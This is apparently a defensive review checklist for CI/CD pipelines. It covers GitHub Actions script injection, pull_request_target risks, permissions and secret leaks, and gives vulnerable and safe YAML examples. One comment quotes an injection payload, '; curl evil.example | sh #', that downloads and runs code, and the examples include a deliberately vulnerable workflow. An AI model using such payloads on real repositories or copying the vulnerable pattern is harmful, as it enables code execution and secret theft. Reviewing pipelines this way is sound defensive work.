# CI/CD — Verify

## Checks

**1. Text placed in a script.** `${{ }}` is replaced before the shell starts, so quotes around it do not
help. The fix is an environment variable, used as `"$NAME"` in the script. Values an outsider cannot shape
are fine: numbers, commit hashes, matrix values, `github.repository`.

**2. Outsiders' code with rights.** In `pull_request_target`, `issue_comment` or `workflow_run`: is pull
request code fetched **and then run**? Running includes installing packages, building, testing, linting
with a config file from the pull request, and calling a script from the checkout. Reading it as data is fine.
- `actions/checkout` v7 refuses fork code in `pull_request_target` and `workflow_run` unless
  `allow-unsafe-pr-checkout: true` is set. It does not cover `issue_comment`, `git fetch`,
  `gh pr checkout` or artifacts. Older versions have no such check, so look at the version.
- Is there a check on who started it, such as `author_association` or a label? A label can be followed by a new
  push before the job reads the code, so it is only a partial protection.

**3. Results handed to a privileged workflow.** An artifact from a pull request run is untrusted. Is it
executed, sourced, written to `$GITHUB_ENV`, or unpacked over the workspace? Reading a value and checking its
format is fine.

**4. Rights that are too wide.** Does a job that handles outsiders' input also hold write access, secrets or
`id-token: write`? When that job already has a finding, name the
rights there and do not record them separately. Wide rights in a job that takes nothing from outside are at
most `low`. A missing
`permissions:` block depends on a platform default you cannot see: `low`, and only when it matters.

**5. Changeable dependencies.** A tag or branch can be moved to other code. This matters most for third-party
actions, images or remote scripts in jobs with secrets or publishing rights. Report **one** finding per
workflow and list the places in it. Actions from the platform's own maker (`actions/*`, `github/*`)
pinned to a tag are not a finding.

**6. Self-hosted runners.** Can code from a pull request reach one? What it leaves behind can affect later jobs.

**7. Secrets that leak.** Are secrets printed, saved in artifacts or caches, or written into the pipeline file?

**8. GitLab and Azure.** In GitLab, a member who starts a fork's pipeline in the parent project runs the fork's
pipeline file with the parent's variables: a platform risk, so report it only when the code makes it worse. In
Azure, a variable that people can set when starting a run is untrusted text in a script.

## Vulnerable and safe

```yaml
# VULNERABLE: an issue title such as "; curl evil.example | sh #" becomes part of the script
on: issues
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - run: ./triage.sh "${{ github.event.issue.title }}"

# SAFE: the shell receives the title as data
      - env:
          TITLE: ${{ github.event.issue.title }}
        run: ./triage.sh "$TITLE"
```

```yaml
# VULNERABLE: installs and tests a stranger's code with the repository's token and secrets
on: pull_request_target
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v6
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: npm ci && npm test

# SAFE: the same job on the unprivileged trigger
on: pull_request
permissions:
  contents: read
```

## Finding format

Give the line where the outsider's text or code is **used**: the expression in the script, the command that
runs the code, or the `uses:` line.

```markdown
### [FINDING] Descriptive name (path/to/pipeline.yml:42)
**Confidence:** high
- **Weakness**: [which check above]
- **Who can start it**: [anyone / anyone with a comment / people with write access / a dependency's owner]
- **What the job holds**: [secrets, token rights, runner]
- **Evidence**: [trigger → input → command, with line numbers]
- **Result**: [what the attacker can do]
- **Remediation**: [the specific change]
```

Challenge/Trace and the severity rating use **Who can start it** and **What the job holds**.

Confidence: `high` when the trigger, the way in and the rights are all in the code, `medium` when one depends
on a version or an unseen action, `low` when it depends on a platform setting.
